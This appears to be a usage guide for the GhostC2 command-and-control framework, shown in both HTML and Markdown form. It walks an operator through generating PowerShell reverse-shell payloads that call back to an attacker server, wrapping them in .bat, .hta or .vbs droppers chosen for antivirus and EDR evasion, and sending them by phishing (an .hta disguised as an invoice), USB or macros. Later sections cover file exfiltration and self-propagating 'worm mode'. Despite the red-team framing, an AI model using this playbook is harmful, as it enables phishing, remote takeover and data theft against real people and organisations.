<html><head></head><body><h1>🏁 GhostC2: Operator Usage Walkthrough</h1>
<hr>
<h2>1️⃣ When to Use GhostC2</h2>
<ul>
<li>
<p><strong>Red team engagements:</strong> To simulate post-exploitation, persistence, and lateral movement on Windows or Linux.</p>
</li>
<li>
<p><strong>Adversary simulation labs:</strong> To practice C2 operations, payload delivery, and live forensics defense.</p>
</li>
<li>
<p><strong>Malware analysis/sandboxing:</strong> To test payload delivery, evasion, and beacon handling in a contained environment.</p>
</li>
</ul>
<hr>
<h2>2️⃣ How to Set Up</h2>
<h3>a) Initial Setup</h3>
<ul>
<li>
<p>Clone the repo and install requirements:</p>
<pre><code class="language-bash">pip install flask flask-login flask-socketio eventlet pyinstaller
</code></pre>
</li>
<li>
<p>Start the server:</p>
<pre><code class="language-bash">cd server
python app.py
</code></pre>
</li>
<li>
<p>Visit <a href="http://localhost:8080/">http://localhost:8080</a> and log in:</p>
<pre><code>Username: admin
Password: ghostpass123
</code></pre>
</li>
</ul>
<hr>
<h2>3️⃣ Payload Generation: Choosing the Right Tool</h2>
<h3>a) Python Agent (general use, best for testing)</h3>
<ul>
<li>
<p>Use when you want a classic C2 agent on a Windows or Linux target.</p>
</li>
<li>
<p>Generate with:</p>
<pre><code class="language-bash">python tools/generate_payload.py --c2 &lt;YOUR_SERVER&gt;/beacon --result &lt;YOUR_SERVER&gt;/result
</code></pre>
</li>
<li>
<p>Add <code inline="">--exe</code> to make a Windows executable.</p>
</li>
<li>
<p>Deploy by running directly on the target (Python or .exe).</p>
</li>
</ul>
<h3>b) PowerShell Payload (stealth reverse shell)</h3>
<ul>
<li>
<p>Use when you want a direct PowerShell reverse shell, often for <em>initial access</em> or <em>lateral movement</em> on Windows.</p>
</li>
</ul>
<hr>
<h2>4️⃣ Droppers: When &amp; How to Use Each Type</h2>

Wrapper | When to Use | Strengths | Example Use Case
-- | -- | -- | --
.bat | User double-click, initial access | Works everywhere, direct, easy to disguise | Phishing with fake shortcut
.hta | Office/HTML lure, weaponized document | Anti-virus bypass, hides PowerShell window | Phishing, CVE exploits
.vbs | Email macro, file share persistence | Simple, often ignored by EDR, can run PS | Lateral move, email attachment


<hr>
<h2>💡 Real-World Example (Phishing Initial Access)</h2>
<ol>
<li>
<p>Generate a PowerShell payload with your callback IP.</p>
</li>
<li>
<p>Paste it into the dropper generator, choose <strong>.hta</strong>.</p>
</li>
<li>
<p>Email the .hta file disguised as an invoice to your test user.</p>
</li>
<li>
<p>When they open, you get a reverse shell on your dashboard.</p>
</li>
</ol></body></html># 🏁 GhostC2: Operator Usage Walkthrough

---

## 1️⃣ When to Use GhostC2

* **Red team engagements:** To simulate post-exploitation, persistence, and lateral movement on Windows or Linux.
* **Adversary simulation labs:** To practice C2 operations, payload delivery, and live forensics defense.
* **Malware analysis/sandboxing:** To test payload delivery, evasion, and beacon handling in a contained environment.

---

## 2️⃣ How to Set Up

### a) Initial Setup

* Clone the repo and install requirements:

  ```bash
  pip install flask flask-login flask-socketio eventlet pyinstaller
  ```
* Start the server:

  ```bash
  cd server
  python app.py
  ```
* Visit [http://localhost:8080/](http://localhost:8080) and log in:

  ```
  Username: admin
  Password: ghostpass123
  ```

---

## 3️⃣ Payload Generation: Choosing the Right Tool

### a) Python Agent (general use, best for testing)

* Use when you want a classic C2 agent on a Windows or Linux target.
* Generate with:

  ```bash
  python tools/generate_payload.py --c2 <YOUR_SERVER>/beacon --result <YOUR_SERVER>/result
  ```
* Add `--exe` to make a Windows executable.
* Deploy by running directly on the target (Python or .exe).

### b) PowerShell Payload (stealth reverse shell)

* Use when you want a direct PowerShell reverse shell, often for *initial access* or *lateral movement* on Windows.

---

## 4️⃣ Droppers: When & How to Use Each Type

| Wrapper  | When to Use                           | Strengths                                  | Example Use Case               |
| -------- | ------------------------------------- | ------------------------------------------ | ------------------------------ |
| **.bat** | User double-click, initial access     | Works everywhere, direct, easy to disguise | Phishing with fake shortcut    |
| **.hta** | Office/HTML lure, weaponized document | Anti-virus bypass, hides PowerShell window | Phishing, CVE exploits         |
| **.vbs** | Email macro, file share persistence   | Simple, often ignored by EDR, can run PS   | Lateral move, email attachment |

---

## 5️⃣ Step-by-Step: Generating & Deploying a Dropper

### a) Generate Your Reverse Shell .ps1 Payload

* In the dashboard, click **“Generate PowerShell Payload”**.
* Set callback IP/port (edit `ps_builder.py` if needed).
* Download and inspect your `.ps1` file.

### b) Create a Dropper with Your Payload

1. Go to **“Generate PS Dropper”** in the dashboard.
2. Paste your `.ps1` code in the big box.
3. Select **.bat**, **.hta**, or **.vbs** based on your attack scenario.
4. **Leave “Base64-encode PowerShell” checked** (unless you know you need raw inline mode).
5. Name your output file (e.g., `invoice.hta`) or let it default.
6. Click **Generate Dropper**.
7. Download the resulting file.

### c) Deploy on Target

* **.bat:**
  Email or USB, user double-clicks. Can be disguised as shortcut.
* **.hta:**
  Can be attached to Office macros, HTML lures, or launched via browser. Often bypasses AV.
* **.vbs:**
  Use for old-school macro attacks, autoruns, or network shares.

---

## 6️⃣ Start Your Listener

* Make sure you have the **PowerShell handler** running on your C2 server:

  ```bash
  sudo python3 server/ps_handler.py
  ```

  (Default is port 1443; matches your payload.)

---

## 7️⃣ What to Expect

* Target runs the dropper:

  * Powershell reverse shell launches, connects back to your server.
  * Beacon appears on the GhostC2 dashboard.
* Interact via live shell, tasking, file browser, exfil, etc.

---

## 8️⃣ Key Usage Tips

* **Base64-encoded droppers** will reliably run any PowerShell code, no matter how complex.
* **HTA/VBS** droppers can sometimes bypass AV/EDR due to their native scripting context.
* Use **tasking** in the dashboard to:

  * Browse files
  * Exfil files (getfile)
  * Run recon and post-ex commands
  * Push additional payloads (“worm mode” for lateral movement)
* All file exfil appears in `server/downloads/<hostname>/` on your C2 server.

---

## 9️⃣ When to Use Inline (non-base64) Mode

* Only for super-simple, single-line PowerShell.
* Use base64 for everything else (it’s the default).

---

## 🔒 OPSEC Notes

* Never use outside a test or authorized red team environment.
* Always test in a sandbox or isolated VM.
* Don’t upload samples to VirusTotal if you want to keep them private.
* Change C2 URLs/hostnames as needed per campaign.

---

## 📝 Summary Table

| Step                 | What To Do                                              | Notes                                      |
| -------------------- | ------------------------------------------------------- | ------------------------------------------ |
| 1. Start server      | `python3 server/app.py`                                 | Dashboard at :8080                         |
| 2. Generate payload  | Use dashboard or CLI (`generate_payload.py`)            | Python or PowerShell agent                 |
| 3. Make dropper      | Use “Generate PS Dropper” for .bat/.hta/.vbs            | Paste .ps1, choose wrapper, click Generate |
| 4. Download & deploy | Download from dashboard, deliver to target              | Use phishing, USB, macro, etc.             |
| 5. Run handler       | `sudo python3 server/ps_handler.py` (port 1443 default) | Needed for reverse shell                   |
| 6. Operate           | See beacons, interact, exfil, scan, propagate           | All through web dashboard                  |

---

## 💡 Real-World Example (Phishing Initial Access)

1. Generate a PowerShell payload with your callback IP.
2. Paste it into the dropper generator, choose **.hta**.
3. Email the .hta file disguised as an invoice to your test user.
4. When they open, you get a reverse shell on your dashboard.